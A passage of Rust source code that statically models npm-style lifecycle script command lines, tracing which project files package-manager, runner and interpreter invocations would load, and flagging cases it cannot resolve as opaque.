        self.0.skip_seq(seq).map(|()| None)
    }
    fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Self::Value, A::Error> {
        let child = self.0.child::<A::Error>()?;
        let mut entries = Vec::new();
        while let Some(name) = map.next_key::<String>()? {
            let value = map.next_value_seed(ScriptValueSeed(child))?;
            entries.push((name, value));
        }
        Ok(Some(entries))
    }
}

/// Seed for one script body: `Some` for strings, `None` (after skipping) otherwise.
struct ScriptValueSeed(SkipSeed);

impl<'de> DeserializeSeed<'de> for ScriptValueSeed {
    type Value = Option<String>;

    fn deserialize<D: de::Deserializer<'de>>(self, d: D) -> Result<Self::Value, D::Error> {
        d.deserialize_any(ScriptValueVisitor(self.0))
    }
}

/// Visitor for one script body.
struct ScriptValueVisitor(SkipSeed);

impl<'de> Visitor<'de> for ScriptValueVisitor {
    type Value = Option<String>;

    fn expecting(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("a script command string")
    }
    fn visit_bool<E: de::Error>(self, _: bool) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_i64<E: de::Error>(self, _: i64) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_u64<E: de::Error>(self, _: u64) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_f64<E: de::Error>(self, _: f64) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_str<E: de::Error>(self, v: &str) -> Result<Self::Value, E> {
        Ok(Some(v.to_owned()))
    }
    fn visit_string<E: de::Error>(self, v: String) -> Result<Self::Value, E> {
        Ok(Some(v))
    }
    fn visit_unit<E: de::Error>(self) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_none<E: de::Error>(self) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_seq<A: SeqAccess<'de>>(self, seq: A) -> Result<Self::Value, A::Error> {
        self.0.skip_seq(seq).map(|()| None)
    }
    fn visit_map<A: MapAccess<'de>>(self, map: A) -> Result<Self::Value, A::Error> {
        self.0.skip_map(map).map(|()| None)
    }
}

// ----- static shell model ----------------------------------------------------------------------

/// Programs that never load project files as code (their arguments are not targets).
const INERT_PROGRAMS: &[&str] = &[
    ":", "[", "basename", "cat", "chmod", "date", "dirname", "echo", "exit", "export", "false",
    "grep", "head", "husky", "is-ci", "mkdir", "printenv", "printf", "pwd", "rimraf", "rm",
    "rmdir", "set", "sleep", "sort", "tail", "tee", "test", "touch", "true", "tsc", "unset",
    "wait", "wc", "which",
];

/// Programs that copy/link files: their non-flag arguments are recorded as targets.
const COPY_PROGRAMS: &[&str] = &[
    "copyfiles",
    "cp",
    "cpx",
    "cpy",
    "install",
    "ln",
    "mv",
    "ncp",
    "rsync",
];

/// Transparent command prefixes and shell keywords skipped before the real program.
const PREFIX_WORDS: &[&str] = &[
    "!",
    "builtin",
    "command",
    "cross-env",
    "do",
    "elif",
    "else",
    "exec",
    "if",
    "nohup",
    "shx",
    "then",
    "time",
    "until",
    "while",
    "{",
];

/// Shell keywords that close a compound command and carry no program.
const CLOSING_WORDS: &[&str] = &["done", "esac", "fi", "}"];

/// Package-manager flags that neither change the target package nor the executed script.
const PM_BOOL_FLAGS: &[&str] = &[
    "--color",
    "--foreground-scripts",
    "--if-present",
    "--ignore-scripts",
    "--no-color",
    "--no-progress",
    "--offline",
    "--prefer-offline",
    "--quiet",
    "--silent",
    "--verbose",
    "-d",
    "-q",
    "-s",
];

/// `yarn` / `pnpm` builtin subcommands (install, mutate, or relocate; never project scripts).
const PM_BUILTINS: &[&str] = &[
    "add",
    "audit",
    "ci",
    "config",
    "create",
    "dedupe",
    "i",
    "import",
    "init",
    "install",
    "link",
    "outdated",
    "pack",
    "patch",
    "prune",
    "publish",
    "rb",
    "rebuild",
    "remove",
    "rm",
    "set",
    "unlink",
    "up",
    "update",
    "upgrade",
    "why",
    "workspace",
    "workspaces",
];

/// `bun <subcommand>` builtins that take precedence over `package.json` scripts.
const BUN_BUILTINS: &[&str] = &[
    "a", "add", "audit", "build", "c", "create", "i", "info", "init", "install", "link",
    "outdated", "patch", "pm", "publish", "remove", "repl", "rm", "test", "unlink", "update",
    "upgrade", "why",
];

/// Boolean flags of `run-s` / `run-p` / `npm-run-all`.
const RUN_ALL_BOOL_FLAGS: &[&str] = &[
    "--aggregate-output",
    "--continue-on-error",
    "--parallel",
    "--print-label",
    "--print-name",
    "--race",
    "--sequential",
    "--serial",
    "--silent",
    "-c",
    "-l",
    "-n",
    "-p",
    "-r",
    "-s",
];

/// Boolean flags of `concurrently`.
const CONCURRENTLY_BOOL_FLAGS: &[&str] = &[
    "--group",
    "--handle-input",
    "--kill-others",
    "--kill-others-on-fail",
    "--no-color",
    "--pad-prefix",
    "--passthrough-arguments",
    "--raw",
    "--timings",
    "-P",
    "-g",
    "-i",
    "-k",
    "-r",
];

/// Value-taking flags of `concurrently` (the value is not a command).
const CONCURRENTLY_VALUE_FLAGS: &[&str] = &[
    "--default-input-target",
    "--hide",
    "--kill-signal",
    "--max-processes",
    "--name-separator",
    "--names",
    "--prefix",
    "--prefix-colors",
    "--prefix-length",
    "--restart-after",
    "--restart-tries",
    "--success",
    "--timestamp-format",
    "-c",
    "-ks",
    "-l",
    "-m",
    "-n",
    "-p",
    "-s",
    "-t",
];

/// Interpreter families with distinct option grammars.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum InterpKind {
    Node,
    Python,
    Shell,
    Perl,
    Ruby,
    Deno,
}

/// Option grammar of an interpreter.
struct InterpSpec {
    kind: InterpKind,
    /// Flags whose value is a code module/path that is loaded (recorded as a target).
    path_flags: &'static [&'static str],
    /// Flags whose value is not a script (skipped).
    value_flags: &'static [&'static str],
    /// Flags without a value.
    bool_flags: &'static [&'static str],
    /// Flags that execute inline code, read stdin, or relocate resolution (opaque).
    opaque_flags: &'static [&'static str],
}

const NODE_SPEC: InterpSpec = InterpSpec {
    kind: InterpKind::Node,
    path_flags: &[
        "--experimental-loader",
        "--import",
        "--loader",
        "--require",
        "-r",
    ],
    value_flags: &[
        "--compiler",
        "--compiler-options",
        "--conditions",
        "--cpu-prof-dir",
        "--diagnostic-dir",
        "--disable-warning",
        "--dns-result-order",
        "--env-file",
        "--env-file-if-exists",
        "--experimental-specifier-resolution",
        "--heap-prof-dir",
        "--heapsnapshot-signal",
        "--icu-data-dir",
        "--input-type",
        "--inspect-port",
        "--max-old-space-size",
        "--max-semi-space-size",
        "--openssl-config",
        "--project",
        "--redirect-warnings",
        "--report-dir",
        "--report-directory",
        "--report-filename",
        "--report-signal",
        "--secure-heap",
        "--secure-heap-min",
        "--stack-size",
        "--test-concurrency",
        "--test-name-pattern",
        "--test-reporter",
        "--test-reporter-destination",
        "--title",
        "--tsconfig",
        "--unhandled-rejections",
        "--watch-path",
        "-C",
        "-O",
        "-P",
    ],
    bool_flags: &[
        "--abort-on-uncaught-exception",
        "--check",
        "--enable-source-maps",
        "--esm",
        "--experimental-json-modules",
        "--experimental-modules",
        "--experimental-strip-types",
        "--experimental-transform-types",
        "--experimental-vm-modules",
        "--expose-gc",
        "--files",
        "--frozen-intrinsics",
        "--inspect",
        "--inspect-brk",
        "--no-deprecation",
        "--no-warnings",
        "--pending-deprecation",
        "--prefer-ts-exts",
        "--preserve-symlinks",
        "--preserve-symlinks-main",
        "--swc",
        "--throw-deprecation",
        "--trace-deprecation",
        "--trace-uncaught",
        "--trace-warnings",
        "--transpile-only",
        "--watch",
        "-H",
        "-T",
        "-c",
    ],
    opaque_flags: &[
        "--cwd",
        "--dir",
        "--eval",
        "--interactive",
        "--print",
        "--run",
        "-e",
        "-i",
        "-p",
    ],
};

const PYTHON_SPEC: InterpSpec = InterpSpec {
    kind: InterpKind::Python,
    path_flags: &[],
    value_flags: &["--check-hash-based-pycs", "-W", "-X"],
    bool_flags: &[
        "-B", "-E", "-I", "-O", "-OO", "-P", "-R", "-S", "-b", "-bb", "-d", "-i", "-q", "-s", "-u",
        "-v", "-x",
    ],
    opaque_flags: &["-c"],
};

const SHELL_SPEC: InterpSpec = InterpSpec {
    kind: InterpKind::Shell,
    path_flags: &["--init-file", "--rcfile"],
    value_flags: &[],
    bool_flags: &[
        "--login",
        "--noediting",
        "--noprofile",
        "--norc",
        "--posix",
        "--restricted",
        "--verbose",
    ],
    opaque_flags: &[],
};

const PERL_SPEC: InterpSpec = InterpSpec {
    kind: InterpKind::Perl,
    path_flags: &[],
    value_flags: &[],
    bool_flags: &["-T", "-W", "-a", "-c", "-l", "-n", "-p", "-s", "-t", "-w"],
    opaque_flags: &["-E", "-e"],
};

const RUBY_SPEC: InterpSpec = InterpSpec {
    kind: InterpKind::Ruby,
    path_flags: &["-r"],
    value_flags: &["-I"],
    bool_flags: &["-W", "-d", "-v", "-w"],
    opaque_flags: &["-C", "-e"],
};

const DENO_SPEC: InterpSpec = InterpSpec {
    kind: InterpKind::Deno,
    path_flags: &["--config", "--import-map", "--preload", "-c"],
    value_flags: &["--cert", "--location", "--lock", "--seed"],
    bool_flags: &[
        "--allow-all",
        "--no-check",
        "--no-prompt",
        "--quiet",
        "--reload",
        "--unstable",
        "--watch",
        "-A",
        "-q",
        "-r",
    ],
    opaque_flags: &["--eval"],
};

/// Returns the option grammar for a known script interpreter.
fn interpreter_spec(program: &str) -> Option<&'static InterpSpec> {
    match program {
        "node" | "nodejs" | "ts-node" | "ts-node-esm" | "tsx" | "esno" | "babel-node" | "zx" => {
            Some(&NODE_SPEC)
        }
        "python" | "python2" | "python3" => Some(&PYTHON_SPEC),
        "sh" | "bash" | "zsh" | "dash" | "ksh" => Some(&SHELL_SPEC),
        "perl" => Some(&PERL_SPEC),
        "ruby" => Some(&RUBY_SPEC),
        "deno" => Some(&DENO_SPEC),
        _ => None,
    }
}

/// Returns `true` if `word` is a package-manager flag that does not alter the run target.
fn is_pm_bool_flag(word: &str) -> bool {
    PM_BOOL_FLAGS.contains(&word) || word.starts_with("--loglevel=")
}

/// Returns `(index_of_first_non_flag, all_flags_known)` for leading package-manager flags.
fn skip_pm_flags(args: &[String]) -> (usize, bool) {
    let mut clean = true;
    let mut i = 0;
    while let Some(arg) = args.get(i).filter(|a| a.starts_with('-')) {
        if !is_pm_bool_flag(arg) {
            clean = false;
        }
        i += 1;
    }
    (i, clean)
}

/// Locates the script name in `npm run`-style arguments: `(name_index, clean)` where `clean`
/// is `false` if any extra argument or unknown flag could change the executed command.
fn script_arg(args: &[String]) -> (Option<usize>, bool) {
    let mut clean = true;
    let mut idx = None;
    for (k, arg) in args.iter().enumerate() {
        if idx.is_none() && !arg.starts_with('-') {
            idx = Some(k);
        } else if !(arg.starts_with('-') && is_pm_bool_flag(arg)) {
            clean = false;
        }
    }
    (idx, clean)
}

/// Returns `true` for glob patterns used by `npm-run-all` / `concurrently` script selectors.
fn has_glob(word: &str) -> bool {
    word.contains(['*', '?', '{', '['])
}

/// Returns `true` if a `-r`/`--import` style value names a local module path (bare names are
/// packages resolved from `node_modules`).
fn looks_like_module_path(value: &str) -> bool {
    value.contains('/') || has_script_extension(value)
}

/// Returns `true` if a `bun run` argument names a file rather than a script/binary.
fn looks_like_bun_path(arg: &str) -> bool {
    let lower = arg.to_ascii_lowercase();
    arg.contains('/')
        || [".js", ".ts", ".mjs", ".cjs", ".mts", ".cts", ".jsx", ".tsx"]
            .iter()
            .any(|ext| lower.ends_with(ext))
}

/// Recursion counters for the static shell model.
#[derive(Debug, Clone, Copy)]
struct Nesting {
    /// Depth of `npm run`-style script indirections.
    scripts: usize,
    /// Depth of inline command nesting within one script.
    commands: usize,
}

impl Nesting {
    const fn deeper(self) -> Self {
        Self {
            scripts: self.scripts,
            commands: self.commands + 1,
        }
    }
}

/// Runs the static shell model over all lifecycle scripts of `table`.
fn extract_from_table(manifest_dir_folded: &str, table: &ScriptTable) -> LifecycleExtraction {
    let root: Vec<String> = manifest_dir_folded
        .split('/')
        .filter(|seg| !seg.is_empty() && *seg != ".")
        .map(str::to_owned)
        .collect();
    let mut ex = Extractor {
        table,
        root,
        targets: BTreeSet::new(),
        visited: BTreeSet::new(),
        opaque: false,
    };
    for name in LIFECYCLE_SCRIPTS {
        ex.run_script(name, 0);
    }
    let folded: BTreeSet<String> = ex
        .targets
        .iter()
        .map(|t| crate::path::normalize::fold_path(t))
        .collect();
    LifecycleExtraction {
        targets: folded.into_iter().collect(),
        opaque_root: ex.opaque,
    }
}

/// Static, conservative interpreter of npm script command lines.
struct Extractor<'a> {
    table: &'a ScriptTable,
    /// Manifest directory components (workspace-relative).
    root: Vec<String>,
    /// Unfolded workspace-relative targets.
    targets: BTreeSet<String>,
    /// Script names already analyzed (scripts always run from the manifest directory).
    visited: BTreeSet<String>,
    /// Set when completeness cannot be guaranteed.
    opaque: bool,
}

impl Extractor<'_> {
    /// Analyzes every body of script `name` (no-op for unknown names).
    fn run_script(&mut self, name: &str, depth: usize) {
        let table = self.table;
        if table.non_string.contains(name) {
            self.opaque = true;
        }
        let Some(bodies) = table.bodies.get(name) else {
            return;
        };
        if depth > MAX_SCRIPT_RECURSION {
            self.opaque = true;
            return;
        }
        if !self.visited.insert(name.to_owned()) {
            return;
        }
        for body in bodies {
            let mut cwd = self.root.clone();
            self.run_line(
                body,
                &mut cwd,
                Nesting {
                    scripts: depth,
                    commands: 0,
                },
            );
        }
    }

    /// Follows `pre<name>`, `<name>`, and `post<name>` as `npm run <name>` would; returns
    /// whether `<name>` exists.
    fn run_named(&mut self, name: &str, cwd: &[String], nest: Nesting) -> bool {
        if cwd != self.root.as_slice() {
            // The package manager resolves scripts from the nearest manifest of the current
            // directory, which may be a different package.
            self.opaque = true;
        }
        if !self.table.contains(name) {
            return false;
        }
        let depth = nest.scripts + 1;
        self.run_script(&format!("pre{name}"), depth);
        self.run_script(name, depth);
        self.run_script(&format!("post{name}"), depth);
        true
    }

    /// Analyzes a full command line with `cwd` tracking across `&&`, `||`, `;`, and subshells.
    fn run_line(&mut self, line: &str, cwd: &mut Vec<String>, nest: Nesting) {
        if nest.commands > MAX_COMMAND_NESTING {
            self.opaque = true;
            return;
        }
        if line.contains(['$', '`']) {
            // Parameter expansion, command substitution, or backticks.
            self.opaque = true;
        }
        let tokens = tokenize_shell(line);
        let mut stack: Vec<Vec<String>> = Vec::new();
        for (i, token) in tokens.iter().enumerate() {
            match token {
                ShellToken::Sep(Sep::Open) => stack.push(cwd.clone()),
                ShellToken::Sep(Sep::Close) => match stack.pop() {
                    Some(prev) => *cwd = prev,
                    None => self.opaque = true,
                },
                ShellToken::Sep(_) => {}
                ShellToken::Words(words) => {
                    let is_async = |j: Option<usize>| {
                        matches!(
                            j.and_then(|j| tokens.get(j)),
                            Some(ShellToken::Sep(Sep::Pipe | Sep::Background))
                        )
                    };
                    let piped = is_async(i.checked_sub(1)) || is_async(Some(i + 1));
                    self.run_command(words, cwd, piped, nest);
                }
            }
        }
    }

    /// Analyzes one simple command.
    fn run_command(&mut self, words: &[String], cwd: &mut Vec<String>, piped: bool, nest: Nesting) {
        if nest.commands > MAX_COMMAND_NESTING {
            self.opaque = true;
            return;
        }
        let mut i = 0;
        while let Some(word) = words.get(i) {
            let w = word.as_str();
            if is_env_assignment(w) || PREFIX_WORDS.contains(&w) {
                i += 1;
            } else if w == "env" {
                i += 1;
                while let Some(opt) = words.get(i).filter(|o| o.starts_with('-')) {
                    match opt.as_str() {
                        "-i" | "--ignore-environment" | "-0" | "--null" => i += 1,
                        "-u" | "--unset" => i += 2,
                        _ => {
                            self.opaque = true;
                            i += 1;
                        }
                    }
                }
            } else if w == "cross-env-shell" {
                let rest = words.get(i + 1..).unwrap_or(&[]);
                let skip = rest.iter().take_while(|a| is_env_assignment(a)).count();
                let body = rest.get(skip..).unwrap_or(&[]).join(" ");
                self.run_line(&body, &mut cwd.clone(), nest.deeper());
                return;
            } else {
                break;
            }
        }
        let Some(program) = words.get(i) else {
            return;
        };
        let rest = words.get(i + 1..).unwrap_or(&[]);
        if program.starts_with('/') {
            // Absolute program: may point back into the workspace.
            self.opaque = true;
            let base = program.rsplit('/').next().unwrap_or(program);
            self.dispatch(base, rest, cwd, piped, nest);
        } else if program.contains('/') {
            // Directly executed workspace-relative file.
            self.push_target(cwd, program);
            self.push_script_like_args(cwd, rest);
        } else {
            self.dispatch(program, rest, cwd, piped, nest);
        }
    }

    /// Dispatches a bare program name.
    fn dispatch(
        &mut self,
        program: &str,
        rest: &[String],
        cwd: &mut Vec<String>,
        piped: bool,
        nest: Nesting,
    ) {
        match program {
            "cd" | "pushd" => self.change_dir(rest, cwd, piped),
            "source" | "." => match rest.first() {
                Some(file) => self.push_target(cwd, file),
                None => self.opaque = true,
            },
            "npx" | "pnpx" | "bunx" => self.exec_tail(rest, cwd, piped, nest),
            "npm" => self.npm(rest, cwd, piped, nest),
            "yarn" | "pnpm" => self.yarn_like(rest, cwd, piped, nest),
            "bun" => self.bun(rest, cwd, piped, nest),
            "run-s" | "run-p" | "npm-run-all" => self.run_all(rest, cwd, nest),
            "concurrently" => self.concurrently(rest, cwd, nest),
            p if CLOSING_WORDS.contains(&p) || INERT_PROGRAMS.contains(&p) => {}
            p if COPY_PROGRAMS.contains(&p) => {
                for arg in rest.iter().filter(|a| !a.starts_with('-')) {
                    self.try_push(cwd, arg);
                }
            }
            p => match interpreter_spec(p) {
                Some(spec) => self.interpreter(spec, rest, cwd, nest),
                None => {
                    // Unknown program/runner (`make`, `cargo`, `gulp`, `eval`, `popd`, ...).
                    self.opaque = true;
                    self.push_script_like_args(cwd, rest);
                }
            },
        }
    }

    /// Best-effort: records non-flag arguments carrying a script extension.
    fn push_script_like_args(&mut self, cwd: &[String], args: &[String]) {
        for arg in args {
            if !arg.starts_with('-') && has_script_extension(arg) {
                self.try_push(cwd, arg);
            }
        }
    }

    /// Updates the virtual working directory for `cd <dir>` / `pushd <dir>`.
    fn change_dir(&mut self, rest: &[String], cwd: &mut Vec<String>, piped: bool) {
        let args: Vec<&str> = rest
            .iter()
            .map(String::as_str)
            .filter(|a| !matches!(*a, "-L" | "-P" | "-e" | "--"))
            .collect();
        let Some(dir) = args.first() else {
            self.opaque = true;
            return;
        };
        if piped
            || args.len() > 1
            || dir.starts_with(['/', '~', '-'])
            || dir.contains(['$', '`', '*', '?', '[', '{', '\\'])
        {
            self.opaque = true;
            return;
        }
        let mut next = cwd.clone();
        for seg in dir.split('/') {
            match seg {
                "" | "." => {}
                ".." => {
                    if next.pop().is_none() {
                        self.opaque = true;
                        return;
                    }
                }
                other => next.push(other.to_owned()),
            }
        }
        *cwd = next;
    }

    /// Records a target that must be resolvable; otherwise marks the extraction opaque.
    fn push_target(&mut self, cwd: &[String], word: &str) {
        if !self.try_push(cwd, word) {
            self.opaque = true;
        }
    }

    /// Joins `word` onto `cwd` and records it; returns `false` for absolute, home-relative,
    /// expanded, globbed, root-escaping, or empty paths.
    fn try_push(&mut self, cwd: &[String], word: &str) -> bool {
        if word.is_empty()
            || word.starts_with(['/', '~', '-'])
            || word
                .chars()
                .any(|c| c.is_whitespace() || c.is_control() || "$`*?{}[]:\\'\"".contains(c))
        {
            return false;
        }
        let mut parts = cwd.to_vec();
        for seg in word.split('/') {
            match seg {
                "" | "." => {}
                ".." => {
                    if parts.pop().is_none() {
                        return false;
                    }
                }
                other => parts.push(other.to_owned()),
            }
        }
        if parts.is_empty() {
            return false;
        }
        self.targets.insert(parts.join("/"));
        true
    }

    /// Handles `npx`/`npm exec`/`yarn dlx`-style execution of the remaining words.
    fn exec_tail(&mut self, rest: &[String], cwd: &mut Vec<String>, piped: bool, nest: Nesting) {
        let mut j = 0;
        while let Some(arg) = rest.get(j) {
            match arg.as_str() {
                "--" => {
                    j += 1;
                    break;
                }
                "-p" | "--package" => j += 2,
                "-c" | "--call" => {
                    match rest.get(j + 1) {
                        Some(body) => self.run_line(body, &mut cwd.clone(), nest.deeper()),
                        None => self.opaque = true,
                    }
                    return;
                }
                a if a.starts_with('-') => j += 1,
                _ => break,
            }
        }
        match rest.get(j..).filter(|t| !t.is_empty()) {
            Some(tail) => self.run_command(tail, cwd, piped, nest.deeper()),
            None => self.opaque = true,
        }
    }

    /// Follows a package-manager script invocation (`clean == false` marks extra arguments).
    fn pm_script(&mut self, name: &str, clean: bool, cwd: &[String], nest: Nesting) -> bool {
        if !clean {
            self.opaque = true;
        }
        self.run_named(name, cwd, nest)
    }

    /// `npm <subcommand> ...`.
    fn npm(&mut self, rest: &[String], cwd: &mut Vec<String>, piped: bool, nest: Nesting) {
        let (j, flags_ok) = skip_pm_flags(rest);
        if !flags_ok {
            self.opaque = true;
        }
        let Some(sub) = rest.get(j) else {
            return;
        };
        let args = rest.get(j + 1..).unwrap_or(&[]);
        match sub.as_str() {
            "run" | "run-script" | "rum" | "urn" => {
                let (idx, clean) = script_arg(args);
                if let Some(name) = idx.and_then(|k| args.get(k)) {
                    self.pm_script(name, clean, cwd, nest);
                }
            }
            "test" | "t" | "tst" | "stop" | "restart" | "start" => {
                let name = match sub.as_str() {
                    "t" | "tst" => "test",
                    other => other,
                };
                let (idx, clean) = script_arg(args);
                let exists = self.pm_script(name, clean && idx.is_none(), cwd, nest);
                if name == "start" && !exists {
                    // `npm start` without a start script runs `node server.js`.
                    self.push_target(cwd, "server.js");
                }
            }
            "exec" | "x" => self.exec_tail(args, cwd, piped, nest),
            _ => self.opaque = true,
        }
    }

    /// `yarn ...` / `pnpm ...`.
    fn yarn_like(&mut self, rest: &[String], cwd: &mut Vec<String>, piped: bool, nest: Nesting) {
        let (j, flags_ok) = skip_pm_flags(rest);
        if !flags_ok {
            self.opaque = true;
        }
        let Some(sub) = rest.get(j) else {
            // Bare `yarn` / `pnpm` installs dependencies.
            self.opaque = true;
            return;
        };
        let args = rest.get(j + 1..).unwrap_or(&[]);
        match sub.as_str() {
            "run" | "run-script" => {
                let (idx, clean) = script_arg(args);
                if let Some(k) = idx {
                    let name = args.get(k).map_or("", String::as_str);
                    if !self.pm_script(name, clean, cwd, nest) {
                        // `yarn run <bin>` falls back to a binary.
                        let tail = args.get(k..).unwrap_or(&[]);
                        self.run_command(tail, cwd, piped, nest.deeper());
                    }
                }
            }
            "exec" | "dlx" => self.exec_tail(args, cwd, piped, nest),
            name if self.table.contains(name) => {
                let (idx, clean) = script_arg(args);
                self.pm_script(name, clean && idx.is_none(), cwd, nest);
            }
            _ if PM_BUILTINS.contains(&sub.as_str()) => self.opaque = true,
            _ => {
                // `node_modules/.bin` binary (`yarn tsc`, `pnpm husky`, ...).
                let tail = rest.get(j..).unwrap_or(&[]);
                self.run_command(tail, cwd, piped, nest.deeper());
            }
        }
    }

    /// `bun ...`.
    fn bun(&mut self, rest: &[String], cwd: &mut Vec<String>, piped: bool, nest: Nesting) {
        let (j, flags_ok) = skip_pm_flags(rest);
        if !flags_ok {
            self.opaque = true;
        }
        let Some(sub) = rest.get(j) else {
            return;
        };
        let args = rest.get(j + 1..).unwrap_or(&[]);
        match sub.as_str() {
            "run" => {
                let mut k = 0;
                while let Some(flag) = args.get(k).filter(|a| a.starts_with('-')) {
                    if !matches!(
                        flag.as_str(),
                        "--bun"
                            | "-b"
                            | "--silent"
                            | "--if-present"
                            | "--watch"
                            | "--hot"
                            | "--smol"
                    ) {
                        self.opaque = true;
                    }
                    k += 1;
                }
                if let Some(arg) = args.get(k) {
                    let after = args.get(k + 1..).unwrap_or(&[]);
                    self.bun_target(
                        arg,
                        after,
                        args.get(k..).unwrap_or(&[]),
                        cwd,
                        piped,
                        nest,
                        true,
                    );
                }
            }
            "x" | "exec" => self.exec_tail(args, cwd, piped, nest),
            other => {
                self.bun_target(
                    other,
                    args,
                    rest.get(j..).unwrap_or(&[]),
                    cwd,
                    piped,
                    nest,
                    false,
                );
            }
        }
    }

    /// Resolves a `bun [run] <arg>` target: script, file path, or binary.
    #[allow(
        clippy::too_many_arguments,
        reason = "flat shell-model context mirrors the other dispatch helpers"
    )]
    fn bun_target(
        &mut self,
        arg: &str,
        after: &[String],
        tail: &[String],
        cwd: &mut Vec<String>,
        piped: bool,
        nest: Nesting,
        via_run: bool,
    ) {
        if self.table.contains(arg) {
            self.pm_script(arg, after.is_empty(), cwd, nest);
            if !via_run && BUN_BUILTINS.contains(&arg) {
                self.opaque = true;
            }
            return;
        }
        if looks_like_bun_path(arg) {
            self.push_target(cwd, arg);
            return;
        }
        if via_run {
            self.run_command(tail, cwd, piped, nest.deeper());
        } else {
            // Builtins such as `bun test` / `bun build` execute project files implicitly.
            self.opaque = true;
        }
    }

    /// `run-s` / `run-p` / `npm-run-all`.
    fn run_all(&mut self, rest: &[String], cwd: &[String], nest: Nesting) {
        let mut j = 0;
        while let Some(arg) = rest.get(j) {
            let a = arg.as_str();
            if a == "--" {
                if rest.len() > j + 1 {
                    self.opaque = true;
                }
                break;
            }
            if a.starts_with('-') {
                if RUN_ALL_BOOL_FLAGS.contains(&a) || a.starts_with("--max-parallel=") {
                    j += 1;
                } else if a == "--max-parallel" {
                    j += 2;
                } else {
                    self.opaque = true;
                    j += 1;
                }
                continue;
            }
            let name = a.split_whitespace().next().unwrap_or("");
            if a.contains(char::is_whitespace) || name.is_empty() || has_glob(name) {
                self.opaque = true;
            }
            if !name.is_empty() && !has_glob(name) {
                self.run_named(name, cwd, nest);
            }
            j += 1;
        }
    }

    /// `concurrently [flags] "cmd" ...` including `npm:<script>` shorthands.
    fn concurrently(&mut self, rest: &[String], cwd: &[String], nest: Nesting) {
        let mut j = 0;
        while let Some(arg) = rest.get(j) {
            let a = arg.as_str();
            if a == "--" {
                j += 1;
                continue;
            }
            if a.starts_with('-') {
                if a.contains('=') || CONCURRENTLY_BOOL_FLAGS.contains(&a) {
                    j += 1;
                } else if CONCURRENTLY_VALUE_FLAGS.contains(&a) {
                    j += 2;
                } else {
                    self.opaque = true;
                    j += 1;
                }
                continue;
            }
            let shorthand = ["npm:", "yarn:", "pnpm:", "bun:"]
                .iter()
                .find_map(|p| a.strip_prefix(p));
            match shorthand {
                Some(script) => {
                    let name = script.split_whitespace().next().unwrap_or("");
                    if script.contains(char::is_whitespace) || name.is_empty() || has_glob(name) {
                        self.opaque = true;
                    }
                    if !name.is_empty() && !has_glob(name) {
                        self.run_named(name, cwd, nest);
                    }
                }
                None => self.run_line(a, &mut cwd.to_vec(), nest.deeper()),
            }
            j += 1;
        }
    }

    /// Parses interpreter options and records the executed script (plus loaded modules).
    fn interpreter(&mut self, spec: &InterpSpec, rest: &[String], cwd: &[String], nest: Nesting) {
        let mut j = 0;
        let mut found = 0usize;
        let mut maybe_value = false;
        let mut end_of_opts = false;
        let mut multi = false;
        while let Some(arg) = rest.get(j) {
            let a = arg.as_str();
            let is_flag = !end_of_opts
                && a.len() > 1
                && (a.starts_with('-') || (spec.kind == InterpKind::Shell && a.starts_with('+')));
            if is_flag {
                if a == "--" {
                    end_of_opts = true;
                    j += 1;
                    continue;
                }
                if spec.kind == InterpKind::Shell
                    && !a.starts_with("--")
                    && a.chars().skip(1).all(|c| c.is_ascii_alphabetic())
                {
                    let letters = a.get(1..).unwrap_or("");
                    if a.starts_with('-') && letters.contains('c') {
                        match rest.get(j + 1) {
                            Some(body) => self.run_line(body, &mut cwd.to_vec(), nest.deeper()),
                            None => self.opaque = true,
                        }
                        return;
                    }
                    if letters.contains('s') {
                        // Script read from stdin.
                        self.opaque = true;
                        return;
                    }
                    j += if letters.contains(['o', 'O']) { 2 } else { 1 };
                    continue;
                }
                if spec.kind == InterpKind::Python && a == "-m" {
                    match rest.get(j + 1) {
                        Some(module) => self.push_target(cwd, &module.replace('.', "/")),
                        None => self.opaque = true,
                    }
                    return;
                }
                if spec.kind == InterpKind::Node && a == "--test" {
                    multi = true;
                    j += 1;
                    continue;
                }
                if spec.opaque_flags.contains(&a) {
                    self.opaque = true;
                    return;
                }
                if spec.path_flags.contains(&a) {
                    if let Some(value) = rest.get(j + 1).filter(|v| looks_like_module_path(v)) {
                        self.push_target(cwd, value);
                    }
                    j += 2;
                    continue;
                }
                if let Some((flag, value)) = a.split_once('=') {
                    if spec.opaque_flags.contains(&flag) {
                        self.opaque = true;
                        return;
                    }
                    if spec.path_flags.contains(&flag) && looks_like_module_path(value) {
                        self.push_target(cwd, value);
                    }
                    j += 1;
                    continue;
                }
                if spec.value_flags.contains(&a) {
                    j += 2;
                    continue;
                }
                if !spec.bool_flags.contains(&a)
                    && !(spec.kind == InterpKind::Deno
                        && (a.starts_with("--allow-")
                            || a.starts_with("--deny-")
                            || a.starts_with("--unstable-")))
                {
                    // Unknown flag: it may consume the next word as its value.
                    maybe_value = true;
                }
                j += 1;
                continue;
            }
            if spec.kind == InterpKind::Deno && found == 0 {
                if matches!(a, "run" | "serve") {
                    j += 1;
                    continue;
                }
                if !a.contains(['/', '.']) {
                    // `deno task`, `deno eval`, `deno test`, ...
                    self.opaque = true;
                    return;
                }
            }
            if spec.kind == InterpKind::Node && found == 0 && a == "watch" {
                // `tsx watch <file>`.
                j += 1;
                continue;
            }
            if a == "-" {
                self.opaque = true;
                return;
            }
            self.push_target(cwd, a);
            found += 1;
            if multi || (maybe_value && found == 1) {
                maybe_value = false;
                j += 1;
                continue;
            }
            return;
        }
        if found == 0 {
            // REPL, stdin, or implicit test discovery.
            self.opaque = true;
        }
    }
}

/// Shell control operators relevant to the static model.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Sep {
    /// `&&`, `||`, `;`, newline.
    List,
    /// `|`, `|&`.
    Pipe,
    /// Trailing `&`.
    Background,
    /// `(`.
    Open,
    /// `)`.
    Close,
}

/// Lexical unit of a shell command line.
#[derive(Debug, Clone, PartialEq, Eq)]
enum ShellToken {
    /// One simple command (redirection targets removed).
    Words(Vec<String>),
    /// A control operator.
    Sep(Sep),
}

/// Incremental shell lexer state.
#[derive(Default)]
